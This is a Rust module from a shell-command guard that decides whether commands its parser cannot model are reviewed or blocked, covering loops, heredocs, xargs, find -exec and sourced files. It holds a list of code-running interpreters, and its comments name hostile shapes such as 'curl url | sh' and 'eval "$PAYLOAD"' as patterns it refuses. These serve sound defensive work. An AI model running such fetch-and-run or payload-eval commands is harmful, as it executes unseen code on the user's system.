//! Keep ordinary shell structure the canonical parser cannot model reviewable.
//!
//! Loops, conditionals, heredocs and redirects defeat the exact model that
//! extension matchers need. Treating that as an evaluation failure blocked
//! them outright, so a fully permitted `gh` call inside a `for` loop, a
//! `gh pr comment` fed by a heredoc, or `gh pr view 12 > pr.json` could not
//! even be approved. Those shapes are now treated like an uncertain
//! observation: they take the strongest floor of every active extension whose
//! programs the text names, or that cannot be recognized by name, and never
//! less than review.
//!
//! Everything that could hide a program or move data keeps the evaluation
//! failure: wrappers, nested executors, command substitution that runs a
//! program the text does not name or that a contributed extension owns (see
//! `substitution`), redirects other
//! than one input heredoc or to a literal path (a plain `~/` or `$HOME/`
//! target counts as the absolute path it expands to; see `home`), redirects
//! after a program
//! that makes links, `PATH` overrides, interpreters and program names built
//! from expansions or globs, as do signed or managed policy and global
//! lockdown.
//!
//! An interpreter is unbounded unless it is the whole command and the program
//! it runs, inline or fed on standard input, was read; it then runs only that
//! program, as it would run a script file. `xargs` and `find -exec` are the
//! exceptions that name their program in the text: standard input, or find's
//! own search, supplies arguments and not the program, so
//! `cat list.txt | xargs rm -f` and `find . -type f -exec basename {} \;` own
//! what the program they name owns. A literal
//! input redirect is not read yet, so `xargs rm -f < list.txt` stays an
//! evaluation failure. An active
//! extension with trust class `external` that owns a program named in the
//! text is not read through, and an unknown name set fails closed: its rules
//! judge arguments standard input supplies, which this text does not hold.
//! A built-in owner of the program `xargs` names still supplies its floor.

use std::collections::BTreeSet;
use std::time::Instant;

use guard_contracts::NativeCommandObservationBatchV1;

use super::{rank, rule_floor, CompiledNativeCommandControls};
use crate::pretool::generic::workspace_redirects;
use crate::CanonicalCommandV1;

#[path = "native_command_unmodeled_bound.rs"]
mod bound;
#[path = "native_command_unmodeled_case.rs"]
mod case_labels;
#[path = "native_command_unmodeled_composed.rs"]
mod composed;
#[path = "native_command_unmodeled_compound.rs"]
mod compound;
pub(crate) use compound::parameters_only_root_paths;
#[path = "native_command_unmodeled_disabled_reach.rs"]
mod disabled_reach;
#[path = "native_command_unmodeled_expansion.rs"]
mod expansion;
#[path = "native_command_unmodeled_fd_exec.rs"]
mod fd_exec;
#[path = "native_command_unmodeled_find_exec.rs"]
mod find_exec;
#[path = "native_command_unmodeled_functions.rs"]
mod functions;
#[path = "native_command_unmodeled_here_string.rs"]
mod here_string;
#[path = "native_command_unmodeled_heredoc.rs"]
mod heredoc;
#[path = "native_command_unmodeled_heredoc_lead.rs"]
mod heredoc_lead;
#[path = "native_command_unmodeled_home.rs"]
mod home;
#[path = "native_command_unmodeled_inline_shell.rs"]
mod inline_shell;
pub(crate) use inline_shell::{
    goes_on_after_a_failure, launch_text_hides_a_protected_path, writes_out_a_protected_path,
};
#[path = "native_command_unmodeled_inner.rs"]
mod inner;
#[path = "native_command_unmodeled_job.rs"]
mod job;
pub(crate) use job::foreground_text;
#[path = "native_command_unmodeled_array_fill.rs"]
mod array_fill;
#[path = "native_command_unmodeled_kubernetes.rs"]
mod kubernetes;
#[path = "native_command_link_makers.rs"]
mod link_makers;
#[path = "native_command_unmodeled_literal_redirects.rs"]
mod literal_redirects;
#[path = "native_command_unmodeled_named_launch.rs"]
mod named_launch;
#[path = "native_command_unmodeled_nested.rs"]
mod nested;
#[cfg(test)]
#[path = "native_command_unmodeled_nested_tests.rs"]
mod nested_tests;
#[path = "native_command_unmodeled_operands.rs"]
mod operands;
#[path = "native_command_unmodeled_own.rs"]
mod own;
#[path = "native_command_unmodeled_parameter_input.rs"]
mod parameter_input;
#[path = "native_command_unmodeled_pieces.rs"]
mod pieces;
#[path = "native_command_unmodeled_quoted_angles.rs"]
mod quoted_angles;
#[path = "native_command_unmodeled_quotes.rs"]
mod quotes;
#[path = "native_command_unmodeled_read_names.rs"]
mod read_names;
#[path = "native_command_unmodeled_redirections.rs"]
mod redirections;
#[path = "native_command_unmodeled_shapes.rs"]
mod shapes;
#[path = "native_command_unmodeled_stdin_python.rs"]
mod stdin_python;
#[path = "native_command_substituted_producers.rs"]
mod substituted_producers;
#[path = "native_command_unmodeled_substitution.rs"]
mod substitution;
#[path = "native_command_unmodeled_substitution_operands.rs"]
mod substitution_operands;
#[path = "native_command_unmodeled_tree_writes.rs"]
mod tree_writes;
#[path = "native_command_unmodeled_version_query.rs"]
mod version_query;
#[path = "native_command_unmodeled_wrapped.rs"]
mod wrapped;
#[path = "native_command_unmodeled_written.rs"]
mod written;
#[path = "native_command_unmodeled_xargs.rs"]
mod xargs;
use case_labels::without_case_labels;
use fd_exec::{fd_exec_programs, text_outside_fd_exec_arguments};
use find_exec::{find_exec_programs, text_outside_exec_arguments, EXEC_ACTIONS};
pub(crate) use functions::without_comments as without_shell_comments;
use link_makers::link_precedes_a_write;
pub(crate) use link_makers::may_leave_a_link;
use literal_redirects::{
    bare_literal_redirects_only, literal_redirects_only, one_file_read_before_a_link,
};
use operands::text_in_command_positions;
pub(crate) use prefix::{
    behind_launcher_prefix, is_named_like_a_launcher, launcher_body, prefix_reads_a_program_file,
    Handover,
};
use quoted_angles::plain_after_heredocs;
pub(crate) use redirections::{without_output_redirections, without_redirections};
pub(crate) use shapes::python_is_builtin_only;
use shapes::{
    data_heredocs, loads_unseen_code_first, without_awk_filters, without_lookups, without_plain_awk,
};
pub(crate) use stdin_python::{
    literal_inherited_pythonpath, local_pythonpath, python_stdin, without_local_pythonpath,
    without_python_timeouts,
};
use substitution::{bounded_substitutions, reviewable_substitutions};
use xargs::{xargs_input_is_named, xargs_names_its_program, xargs_programs};

/// Compatibility owners recognize these programs without a catalog matcher.
const COMPATIBILITY_EXECUTABLES: &[(&str, &[&str])] = &[
    ("command.git", &["git"]),
    ("command.github", &["gh"]),
    ("command.container-runtime", &["docker"]),
    ("command.kubernetes-operations", &["kubectl", "oc"]),
    ("command.kubernetes-secrets", &["kubectl", "oc"]),
];

/// The programs a compatibility-only rule of `extension_id` stands for, when
/// the catalog names them outside the program itself.
pub(super) fn compatibility_executables(extension_id: &str) -> Option<&'static [&'static str]> {
    COMPATIBILITY_EXECUTABLES
        .iter()
        .find(|(id, _)| *id == extension_id)
        .map(|(_, executables)| *executables)
}

const UNMODELED_ERRORS: [&str; 2] = [
    "native_command_compatibility_model_unsupported",
    "native_command_compatibility_context_unsupported",
];

/// Programs that run text they receive, or a program named by a later
/// argument, so they can assemble any command.
const INTERPRETERS: &[&str] = &[
    "timeout",
    "gtimeout",
    "nice",
    "ionice",
    "sudo",
    "doas",
    "stdbuf",
    "chrt",
    "taskset",
    "setsid",
    "flock",
    "chroot",
    "strace",
    "ltrace",
    "unbuffer",
    "caffeinate",
    "fd",
    "-exec",
    "-execdir",
    "-ok",
    "-okdir",
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "csh",
    "tcsh",
    "fish",
    "ash",
    "busybox",
    "pwsh",
    "powershell",
    "cmd",
    "eval",
    "source",
    "exec",
    "xargs",
    "env",
    "python",
    "python2",
    "python3",
    "node",
    "deno",
    "bun",
    "perl",
    "ruby",
    "php",
    "lua",
    "osascript",
    "awk",
    "gawk",
    "mawk",
    "nawk",
    "watch",
    "parallel",
    "su",
    "script",
    "tmux",
    "screen",
    "expect",
];

/// Words that take a command position without being the program.
const SHELL_PREFIXES: &[&str] = &[
    "do", "then", "else", "elif", "while", "until", "if", "!", "time", "command", "builtin",
    "nohup",
];

impl CompiledNativeCommandControls {
    /// Observes `command`, returning the review floor it takes when it is
    /// unmodeled but its possible owners can still be bounded.
    pub(super) fn observe_command(
        &self,
        command: &CanonicalCommandV1,
        deadline: Option<Instant>,
        context: crate::pretool::PathContext<'_>,
        environment: Option<&guard_contracts::GuardExecutionEnvironmentV1>,
    ) -> Result<(NativeCommandObservationBatchV1, Option<&'static str>), &'static str> {
        // Blank and comment lines before the first command run nothing, and no
        // quote or heredoc can be open before it, so the command is the text
        // after them. Kept, a leading `# note` line made a heredoc into
        // `ssh web-1` fail evaluation outright: no rule matched, so a disabled
        // permission for the remote login did not block it.
        let source = &command.normalized_text;
        let stripped = inner::without_leading_comments(source);
        if stripped.len() < source.len() {
            if let Ok(bare) = crate::parse_command(&crate::CommandModelRequestV1 {
                command: stripped.to_owned(),
                dialect: command.dialect.clone(),
                transport: command.transport.clone(),
                extraction_provenance: command.extraction_provenance.clone(),
            }) {
                return self.observe_command(&bare, deadline, context, environment);
            }
        }
        let (mut batch, floor) = self.observe_whole(command, deadline, context, environment)?;
        // Each command of a script of several, and each one written inside
        // another, keeps the rules that own it too.
        let bound = bound::with_bound_programs(source);
        if floor.is_some() || !bound.is_empty() || nested::may_hold_a_command(source) {
            let (observed, piece_floor) =
                self.piece_observations(command, bound, deadline, context, environment);
            pieces::merge(&mut batch, observed);
            return Ok((batch, pieces::stronger(floor, piece_floor)));
        }
        Ok((batch, floor))
    }

    /// `observe_command` for `command` read as one text, without the commands
    /// a script holds.
    pub(super) fn observe_whole(
        &self,
        command: &CanonicalCommandV1,
        deadline: Option<Instant>,
        context: crate::pretool::PathContext<'_>,
        environment: Option<&guard_contracts::GuardExecutionEnvironmentV1>,
    ) -> Result<(NativeCommandObservationBatchV1, Option<&'static str>), &'static str> {
        match self.program.observe_in_with_dispatch(
            command,
            &self.active_extensions,
            deadline,
            context,
            environment,
            Some(&self.candidate_index),
        ) {
            // An escape-free `$'word'` is the word `'word'`, so the floor is
            // read from that spelling (see `shell_plain_ansi_c`).
            Err(error) if UNMODELED_ERRORS.contains(&error) => with_plain_ansi_c_words(command)
                .and_then(|plain| self.unmodeled_floor(&plain, context))
                // No shape covers the whole text, but each command in it may
                // have a floor of its own (see `composed`).
                .or_else(|| self.composed_floor(command, deadline, context, environment))
                .map(|floor| {
                    // The rules that own the program behind a leading
                    // `nohup` or around a heredoc still apply on top of the
                    // floor. A check of
                    // that program that fails or runs out of time keeps the
                    // floor and records why, so the caller settles the
                    // failure on top of it (see `inner_failure`).
                    let batch = self
                        .inner_program_observations(command, deadline, context, environment)
                        .unwrap_or_else(|error| NativeCommandObservationBatchV1 {
                            evaluation_error: Some(error.to_owned()),
                            ..NativeCommandObservationBatchV1::default()
                        });
                    (batch, Some(floor))
                })
                .or_else(|| self.launch_observations(command, deadline, context, environment))
                .ok_or(error),
            observed => observed.map(|batch| (batch, None)),
        }
    }

    /// Whether a managed or locked-down policy is bound, under which a command
    /// that fails evaluation keeps its block and is never made reviewable.
    pub(super) fn binding_settles_failures(&self) -> bool {
        self.global_block
            || self.binding.managed_revision != 0
            || self
                .binding
                .layers
                .iter()
                .any(|layer| layer.global_lockdown || layer.kind != "local-admin")
    }

    /// The strongest floor of every active extension that could own part of
    /// the command, and never less than review. `None` keeps the evaluation
    /// failure.
    fn unmodeled_floor(
        &self,
        command: &CanonicalCommandV1,
        context: crate::pretool::PathContext<'_>,
    ) -> Option<&'static str> {
        if self.binding_settles_failures() || !reviewable_structure(command, context) {
            return None;
        }
        // A lookup such as `command -v doctl` only prints a path: it never
        // runs the program it names, so it owns nothing.
        //
        // An escaped backtick is a literal one. The word reader below ends a
        // command at every backtick, so leaving them in made `grep -F "| \`$f\`
        // |"` read its own operand as a command position holding a parameter,
        // and the markdown row an ordinary release note greps for blocked
        // outright with no approval left to give it.
        let looked = substitution::with_plain_backticks(&without_lookups(&command.normalized_text));
        let text = &looked;
        let heredocs = data_heredocs(text);
        let shell = match &heredocs {
            Some((shell, _)) => shell.clone(),
            None => shell_text(text),
        };
        // A redirection such as `;2>&1` is not a program. It goes before the
        // awk pass, which rejoins words with spaces: `2>&1` became `2 >& 1`,
        // and the lone fd then read as the program hiding the interpreter.
        let bare = without_awk_filters(&without_redirections(&shell));
        let shell = without_awk_filters(&shell);
        let shell = shell.as_str();
        // `$(node --version)` prints one line and runs nothing else, so the
        // interpreter scans read it as the word it prints.
        let unversioned = version_query::without_version_queries(&bare);
        let interpreted = named_words(&joined_quotes(&unversioned));
        // The words that can name a program this text runs. An interpreter's
        // name in an operand position runs nothing: `rg env src` searches for
        // the word, the way `rg bar src` always has, and reading the operand
        // as a program refused it outright with no approval left to give it.
        // A double-quoted `"$HOME/..."` is a fixed path, so it is read as one
        // when telling operands from programs.
        let commanded = named_words(&joined_quotes(&text_in_command_positions(
            &xargs::with_fixed_home(&unversioned),
        )));
        // `source FILE` runs the file's words in this shell, so the file names
        // the programs the command can run. Reading it bounds those owners the
        // way a script file bounds an interpreter's. Until it was read, an
        // ordinary `source .venv/bin/activate && pytest -q` had no owner set at
        // all and was refused outright, with no approval left to give it.
        //
        // A file whose words this scan cannot tell a tame story about still
        // names the programs it holds, and every one of them joins the owners
        // below, so the floor it reaches can only rise. Asking the file to
        // read tamely as well refused ordinary activation scripts outright.
        let sources_files = interpreted.contains("source") || interpreted.contains(".");
        let sourced = if sources_files {
            crate::pretool::sourced_program_sources(command, context)
                .or_else(|| crate::pretool::sourcing_bounded_sources(command, context))
        } else {
            Some(Vec::new())
        };
        // A file this scan could not read is no more opaque than the same
        // file handed to `bash`, which has always reviewed behind an approval
        // card. `~/.nvm/nvm.sh` is the ordinary case: a hidden home path the
        // read screen keeps out of reach, with no marker of its own the way a
        // virtualenv has `pyvenv.cfg`. The shape still has to be only
        // sourcing, and the file still has to be named in the text, so
        // `source $INIT` and `eval evil && source ok.sh` keep their evaluation
        // failure. Nothing is projected from a file that was not read: the
        // owners below come only from text this scan held, including the text
        // of a file read beside one that could not be, and this floor starts
        // at `review` and only rises.
        let sourced_bounded = sources_files && sourced.is_some();
        // A `$` inside single quotes, as in `grep -l 'x$'`, opens no quote
        // (see `opens_dollar_quote`).
        if crate::shell_plain_ansi_c::opens_dollar_quote(shell)
            // Reading `$((...))` as arithmetic rather than a program holds
            // only while every name it reads is bound to a number: a name
            // bound by `read`, `for` or another name may hold a subscript
            // whose substitution runs.
            || (shell.contains("$((") && substitution::arithmetic_reads_unbounded_text(shell))
            // A double-quoted `"$HOME/bin/x.sh"` names the same fixed program
            // `~/bin/x.sh` does. Read as a built name, it blocked an ordinary
            // wait-then-run (`until ...; done; "$HOME/bin/x.sh" 1`) outright,
            // while the `~` spelling reached review.
            || synthesizes_program(
                &unquoted_literal(&substitution::without_arithmetic_brackets(
                    &xargs::with_fixed_home(&substitution::without_clock_arithmetic(shell)),
                )),
                sourced_bounded,
            )
        {
            return None;
        }
        let mut named = named_words(text);
        // Code the launch loads before its own text, which names no program
        // here: every active extension may own what it starts.
        let mut startup_unproven = loads_unseen_code_first(text, context);
        for source in sourced.iter().flatten() {
            // The owners come from the same reading that bounded them. A
            // program named only in a comment or in a wrapper nothing calls
            // runs no more here than it did there, and counting it blocked
            // commands the file could never run: every virtualenv's `pydoc`
            // wrapper names `python`.
            named.extend(named_words(&running_text(source, shell)));
        }
        let xargs_programs = xargs_programs(shell);
        // An `xargs` is read only when the text also says where it reads its
        // operands. A bare one takes the caller's standard input, so the
        // arguments it hands the program are not in this text.
        let xargs_bounded = xargs_programs.is_some() && xargs_input_is_named(shell);
        // No command-position `xargs` is `None`, not an empty program set.
        let xargs_names_program = shell.contains("xargs")
            && xargs_bounded
            && xargs_names_its_program(shell)
            && xargs_programs
                .as_ref()
                .is_some_and(|programs| !programs.is_empty());
        let exec_programs = find_exec_programs(shell);
        // No `-exec` action is `None`, not an empty program set.
        let exec_names_program = exec_programs
            .as_ref()
            .is_some_and(|programs| !programs.is_empty());
        // The words after the program an `-exec` names are that program's
        // arguments, not command positions, so a name that appears only there
        // runs nothing: `find src -exec echo sh {} \;` prints `sh`.
        let outside_exec = if exec_names_program {
            named_words(&joined_quotes(&text_outside_exec_arguments(&bare)))
        } else {
            BTreeSet::new()
        };
        let fd_programs = fd_exec_programs(shell);
        // `fd` stands among the interpreters for the `--exec` it may carry,
        // and it is the only one of them whose ordinary use carries none:
        // `fd -e ts` and `fd -e ts | xargs wc -l` start no program of fd's
        // own. Reading the walk tells the two apart, so an empty set is a
        // bounded `fd` just as a named program is, and `None` is an `fd` this
        // reader could not bind. Until it was read, naming `fd` anywhere in
        // an unmodeled command reached an evaluation failure and blocked
        // outright, with no approval left to give it, while the same walk
        // spelled `find` ran.
        let fd_bounded = fd_programs.is_some();
        let fd_names_program = fd_programs
            .as_ref()
            .is_some_and(|programs| !programs.is_empty());
        // The words after the program an `--exec` names are that program's
        // arguments, not command positions, so a name that appears only there
        // runs nothing: `fd -e ts -x echo sh` prints `sh`.
        let outside_fd_exec = if fd_names_program {
            named_words(&joined_quotes(&text_outside_fd_exec_arguments(&bare)))
        } else {
            BTreeSet::new()
        };
        if INTERPRETERS.iter().any(|name| {
            interpreted.contains(*name)
                && commanded.contains(*name)
                && !(sourced_bounded && matches!(*name, "source" | "."))
                && !(xargs_bounded && *name == "xargs")
                && !(fd_bounded && *name == "fd")
                && !(exec_names_program && EXEC_ACTIONS.contains(name))
                && (!exec_names_program || outside_exec.contains(*name))
                && (!fd_names_program || outside_fd_exec.contains(*name))
        }) {
            // An `xargs` whose operands are not in the text is not bounded by
            // reading a script file. `2>/dev/null xargs gh` still takes its
            // arguments from the caller.
            if commanded.contains("xargs") && !xargs_bounded {
                return None;
            }
            // A program read from a file names the tools it may launch
            // outside the command text, so it counts toward the owners.
            match crate::pretool::sole_program_sources(command, context) {
                Some(sources) => {
                    for source in sources {
                        named.extend(named_words(&source));
                    }
                }
                // Backgrounding or a redirect leaves no segments, so a module
                // launch such as `python3 -m http.server` looks like a script
                // that was never read. The module name is already in the
                // command.
                None if !prefix::interpreter_launch_reads_a_file(&bare, sourced_bounded) => {}
                // A script file behind a trailing `&` is no more opaque than
                // the same file run in the foreground, which this scan does
                // model: `node server.js &` runs what `node server.js` runs.
                // Refusing it here blocked an ordinary dev server outright,
                // with no approval left to give it, while the same text
                // without the `&` ran. The owners stay the ones this text
                // names, so the floor it reaches is still a review.
                None if crate::pretool::backgrounded_launch(command, context) => {}
                // A scheduling prefix leaves no segments either, so the
                // program behind it reads as a script nobody opened even when
                // the same words without the prefix model exactly. The
                // command the prefix runs is the one the text already names,
                // and its own programs count toward the owners below.
                //
                // Read as a list, the files it runs count too, and one that
                // cannot be read may start a program the user turned off.
                None if crate::pretool::prefixed_launch(command, context) => {
                    if launcher_body(&command.normalized_text).is_none() {
                        let listed = compound::listed_inline_sources(
                            &bare,
                            Some(shell),
                            sourced_bounded,
                            context,
                        );
                        startup_unproven |= listed.as_ref().is_none_or(|l| l.startup_unproven);
                        let programs = listed.iter().flat_map(|listed| &listed.programs);
                        named.extend(programs.flat_map(|source| named_words(source)));
                    }
                }
                None if compound::redirected_launch(command, context) => {}
                // The script a substituted launch runs is read as the same
                // launch with the argument typed out, so the programs it
                // names count toward the owners as they do there. A script this
                // scan does not read is the one a listed launch may name too:
                // `bash run.sh $rev` reviews it, and so does this.
                // Words for another program of the list are no part of the
                // launch, so that one is read with the list below.
                None if compound::substituted_launch(command, context)
                    && !substitution::only_other_programs_take_words(text) =>
                {
                    match compound::substituted_launch_sources(command, context) {
                        Some(sources) => {
                            named.extend(sources.iter().flat_map(|source| named_words(source)));
                        }
                        None if compound::unread_script_takes_words(command) => {
                            startup_unproven = true;
                        }
                        None => return None,
                    }
                }
                // A script the step right before wrote from a heredoc that
                // expands nothing runs the body spelled in this text, whose
                // words `named` already holds. The file was not there to read
                // yet, which is all that made it look unopened.
                None if written::runs_only_scripts_it_wrote(text, context) => {}
                None => {
                    // A script this command wrote runs before the others and
                    // could rewrite one, so none of them counts as read.
                    let mixed = written::without_written_launches(text, &bare, shell, context);
                    startup_unproven |= mixed.is_some();
                    let earlier = mixed.iter().flat_map(|left| &left.earlier);
                    named.extend(earlier.flat_map(|source| named_words(source)));
                    let (bare, shell) = mixed
                        .as_ref()
                        .map_or((bare.as_str(), shell), |left| (&left.bare, &left.shell));
                    // With those gone, a program spelled on standard input
                    // leaves no file to open, as when it stands alone.
                    let settled = mixed.is_some()
                        && !prefix::interpreter_launch_reads_a_file(bare, sourced_bounded);
                    if !settled {
                        let listed = compound::listed_inline_sources(
                            bare,
                            Some(shell),
                            sourced_bounded,
                            context,
                        )?;
                        startup_unproven |= listed.startup_unproven;
                        let programs = listed.programs.iter();
                        named.extend(programs.flat_map(|source| named_words(source)));
                    }
                }
            }
        }
        // The programs read out of an `xargs`, a `find -exec` or an
        // `fd --exec`. Reading one leaves the operands standard input, or the
        // walk's own search, supplies unread.
        let delegated: Option<BTreeSet<String>> =
            (xargs_names_program || exec_names_program || fd_names_program).then(|| {
                xargs_programs
                    .iter()
                    .chain(exec_programs.iter())
                    .chain(fd_programs.iter())
                    .flatten()
                    .cloned()
                    .collect()
            });
        // A substitution's output becomes arguments of the command around it,
        // as the operands `xargs` reads become arguments of its program.
        // The heredoc read gets the text before backticks were flattened: a
        // body under an unquoted delimiter expands a backtick even inside
        // quotes, which are plain characters there.
        let bounded = bounded_substitutions(text)
            .or_else(|| reviewable_substitutions(text))
            .or_else(|| {
                heredoc::substitutions_after_data_heredocs(&without_lookups(
                    &command.normalized_text,
                ))
            });
        let substituted = bounded
            .as_ref()
            .is_some_and(|bounded| !bounded.receivers.is_empty());
        // An exported value is not an argument the review card shows in
        // place: it reaches every later program through its environment,
        // where a contributed program reads settings such as the host or
        // repository it acts on. A contributed owner of one of those
        // programs keeps the evaluation failure.
        //
        // A name no program reads for itself (`SDKROOT`, `VERSION`) steers
        // nothing there: a later program sees it only where the text expands
        // it, and the receivers already count every such program. Refusing
        // it blocked `export SDKROOT=$(xcrun --show-sdk-path); cargo build`
        // with no approval left to give, while the unexported spelling
        // reached review. Such a chain still reviews at the owner's floor.
        if bounded.as_ref().is_some_and(|bounded| {
            bounded.exported
                && !bounded.exported_ordinary
                && self.contributed_owner_names_a_program(&bounded.receivers)
        }) {
            return None;
        }
        // An active external command source that owns a program named here,
        // or whose names are unknown, judges arguments this text does not
        // hold, so the evaluation failure stays. Those extensions are
        // inactive until enabled.
        //
        // Any other owner of the receiving program reviews it at its
        // strongest floor below, which is never less than review and is a
        // block when the user turned one of its permissions off. That is
        // what `while read id; do gh pr view $id; done < ids.txt` has always
        // reached with the same unseen words, while `gh pr view "$(cat id)"`
        // and `cat ids.txt | xargs gh pr view` blocked outright with no
        // approval left to give.
        if (delegated.is_some() || substituted) && self.external_source_names_a_program(&named) {
            return None;
        }
        // Every program this text runs is spelled in `bare`: nothing is read
        // from a file or handed to an interpreter, `xargs` or `-exec`.
        let spelled_out = !sources_files
            && delegated.is_none()
            && !INTERPRETERS.iter().any(|name| commanded.contains(*name));
        let mut floor = "review";
        for &index in self.candidate_index.extension_indices() {
            let extension = &self.program.extensions[index];
            let compatibility = compatibility_executables(&extension.extension_id);
            let extension_names = self.program.extension_names(index, compatibility);
            // Code the text does not show may start any program, so the
            // catalog's own floors do not apply to it: a default would block
            // every launch that carries one. What the user turned off still
            // does, for the program it covers is out of reach however it is
            // started.
            let owns = (startup_unproven && self.disabled_by_the_user(index))
                || extension_names
                    .as_ref()
                    .is_none_or(|names| names.is_empty() || !names.is_disjoint(&named));
            if !owns
                || spelled_out
                    && kubernetes::secret_read_out_of_reach(&extension.extension_id, &bare)
            {
                continue;
            }
            if rank(self.extension_floor(index)) > rank(floor) {
                floor = self.extension_floor(index);
            }
        }
        Some(floor)
    }

    /// The strongest floor of every active extension that owns one of
    /// `named`, and never less than review.
    fn owners_floor(&self, named: &BTreeSet<String>) -> &'static str {
        self.candidate_index
            .extension_indices()
            .iter()
            .filter(|&&index| {
                let compatibility =
                    compatibility_executables(&self.program.extensions[index].extension_id);
                self.program
                    .extension_names(index, compatibility)
                    .is_none_or(|names| names.is_empty() || !names.is_disjoint(named))
            })
            .map(|&index| self.extension_floor(index))
            .chain(["review"])
            .max_by_key(|floor| rank(floor))
            .unwrap_or("review")
    }

    /// Whether an active extension lists one of `named` as its program.
    fn owned_program(&self, named: &BTreeSet<String>) -> bool {
        self.candidate_index
            .extension_indices()
            .iter()
            .any(|&index| {
                let compatibility =
                    compatibility_executables(&self.program.extensions[index].extension_id);
                self.program
                    .extension_names(index, compatibility)
                    .is_some_and(|names| !names.is_disjoint(named))
            })
    }

    /// An active extension that is not required lists a program in
    /// `programs`. When some of its rules can match without naming a known
    /// program, the programs it declares and its other rules name still
    /// count. An extension that names none of them is not an owner here.
    fn contributed_owner_names_a_program(&self, programs: &BTreeSet<String>) -> bool {
        self.candidate_index
            .extension_indices()
            .iter()
            .any(|&index| {
                let extension = &self.program.extensions[index];
                if extension.required || !self.active_extensions.contains(&extension.extension_id) {
                    return false;
                }
                let compatibility = compatibility_executables(&extension.extension_id);
                !self
                    .program
                    .extension_known_names(index, compatibility)
                    .is_disjoint(programs)
            })
    }

    /// An active extension with trust class `external` owns a program the
    /// command names. An unknown name set fails closed: that extension can
    /// match without a known program, so it is treated as owning the command.
    fn external_source_names_a_program(&self, named: &BTreeSet<String>) -> bool {
        self.candidate_index
            .extension_indices()
            .iter()
            .any(|&index| {
                let extension = &self.program.extensions[index];
                if extension.trust_class != "external"
                    || !self.active_extensions.contains(&extension.extension_id)
                {
                    return false;
                }
                let compatibility = compatibility_executables(&extension.extension_id);
                let extension_names = self.program.extension_names(index, compatibility);
                extension_names
                    .as_ref()
                    .is_none_or(|names| names.is_empty() || !names.is_disjoint(named))
            })
    }

    /// The user turned the extension off, or one of its permissions.
    fn disabled_by_the_user(&self, index: usize) -> bool {
        let extension = &self.program.extensions[index];
        self.blocked_extensions.contains(&extension.extension_id)
            || extension
                .permissions
                .iter()
                .any(|permission| self.blocked_permissions.contains(&permission.permission_id))
    }

    /// The floor the extension would apply to its strongest rule, as an
    /// uncertain observation owned by it would take.
    fn extension_floor(&self, index: usize) -> &'static str {
        if self.disabled_by_the_user(index) {
            return "block";
        }
        let extension = &self.program.extensions[index];
        self.program
            .extension_rules(index)
            .map(|rule| {
                if self
                    .explicitly_enabled_permissions
                    .contains(&rule.permission_id)
                {
                    "review"
                } else {
                    rule_floor(rule, extension.required)
                }
            })
            .max_by_key(|floor| rank(floor))
            .unwrap_or("review")
    }
}

/// Whether a trailing `&` is all that hides a nested executor.
///
/// The scan stops at the first construct it cannot model, and the background
/// job wins that race: `eval "$PAYLOAD" &` is a background job to the parser
/// and an `eval` to the shell. Read without the `&` it is the nested executor
/// the arm below refuses unless the text names the program it runs, so
/// backgrounding must not be the thing that admits it.
///
/// The foreground text is read here rather than parsed again: a second parse
/// answers for the shape the scan already gave up on, and the question is
/// only which program the text puts in command position.
fn backgrounded_nested_executor(normalized: &str) -> bool {
    let Some(foreground) = crate::pretool::sequential_jobs(normalized) else {
        return false;
    };
    let foreground = foreground.as_str();
    // Both of these name the program they run, so the floor below can still
    // bound them and backgrounding takes nothing away.
    if named_xargs_pipeline(foreground) || named_find_exec(foreground) || named_fd_exec(foreground)
    {
        return false;
    }
    // Only one command of the foreground text has to be the executor, and it
    // need not be the first: `cd src; eval "$CMD" &` and `true || xargs sh &`
    // each put it behind a separator a background job is allowed to carry, and
    // `"eval" "$CMD" &` spells its name in quotes the shell takes off. Every
    // command position is read, with the quotes and the directory stripped, so
    // none of them reaches the floor below on the strength of its first word.
    let literal = unquoted_literal(foreground);
    let programs: Vec<String> = command_words(&literal)
        .filter(|word| !is_assignment(word))
        .map(executor_name)
        .collect();
    if programs.iter().any(|program| {
        matches!(
            program.as_str(),
            "." | "eval" | "exec" | "parallel" | "source" | "xargs"
        )
    }) {
        return true;
    }
    programs
        .iter()
        .any(|program| matches!(program.as_str(), "find" | "fd"))
        && literal.split_whitespace().any(|word| {
            matches!(word, "-exec" | "-execdir" | "-ok" | "-okdir" | "-x" | "-X")
                || word == "--exec"
                || word.starts_with("--exec=")
                || word.starts_with("--exec-batch")
        })
}

/// The program a command-position word names, without the directory, the
/// image extension and the quotes the shell takes off before it resolves the
/// name: `"eval"`, `'ev'al` and `/bin/eval` are each that program.
fn executor_name(word: &str) -> String {
    let word = word.replace('"', "");
    let base = word.rsplit(['/', '\\']).next().unwrap_or(&word);
    let lowered = base.to_ascii_lowercase();
    lowered
        .strip_suffix(".exe")
        .or_else(|| lowered.strip_suffix(".cmd"))
        .unwrap_or(&lowered)
        .to_owned()
}

/// A pipeline whose only data movement is a pipe into an `xargs` that names
/// the program it runs. A pipe into a shell, `curl url | sh`, is not one.
/// A redirect that only discards or merges output, such as a search's
/// `2>/dev/null`, writes nothing a review would need to see.
fn named_xargs_pipeline(text: &str) -> bool {
    let kept: Vec<&str> = text
        .split_whitespace()
        .filter(|word| !DISCARDED_OUTPUT.contains(word))
        .collect();
    text.contains("xargs")
        && xargs_names_its_program(text)
        && xargs_input_is_named(text)
        && !xargs::with_fixed_home(text).contains(['<', '`', '$', '\n'])
        && !moves_data(&unquoted_literal(&kept.join(" ")))
}

/// Redirects that write nowhere but `/dev/null` or the other output stream.
const DISCARDED_OUTPUT: &[&str] = &[
    "2>/dev/null",
    ">/dev/null",
    "1>/dev/null",
    "&>/dev/null",
    "2>&1",
];

/// A `find` whose every `-exec` names the program it runs. find passes the
/// paths it found as that program's operands, and those come from the roots
/// this text already names, so `find src -type f -exec basename {} \;` runs
/// the `basename` the text shows and owns what `basename` owns. Reading it as
/// an unbounded nested executor refused it outright, with no approval left to
/// give it, while `find src -type f -exec cat {} +` was allowed by name.
/// `find . -exec sh -c ...` runs whatever that reads and names no bounded
/// program, so it keeps the evaluation failure, as `xargs sh` does.
fn named_find_exec(text: &str) -> bool {
    let literal = unquoted_literal(text);
    find_exec_programs(text).is_some_and(|programs| !programs.is_empty())
        && !text.contains(['<', '>', '`', '\n'])
        && walk_parameters_are_root_paths(text)
        && !moves_data(&literal)
}

/// Whether every parameter the walk itself reads is a root path.
///
/// find searches the roots this text names, so a parameter inside one leaves
/// the walk unread unless the reader proves it is a root. A parameter in
/// another command of the same text is that command's operand and changes
/// nothing about what the walk searches: in `find "$ROOT" -type d -exec
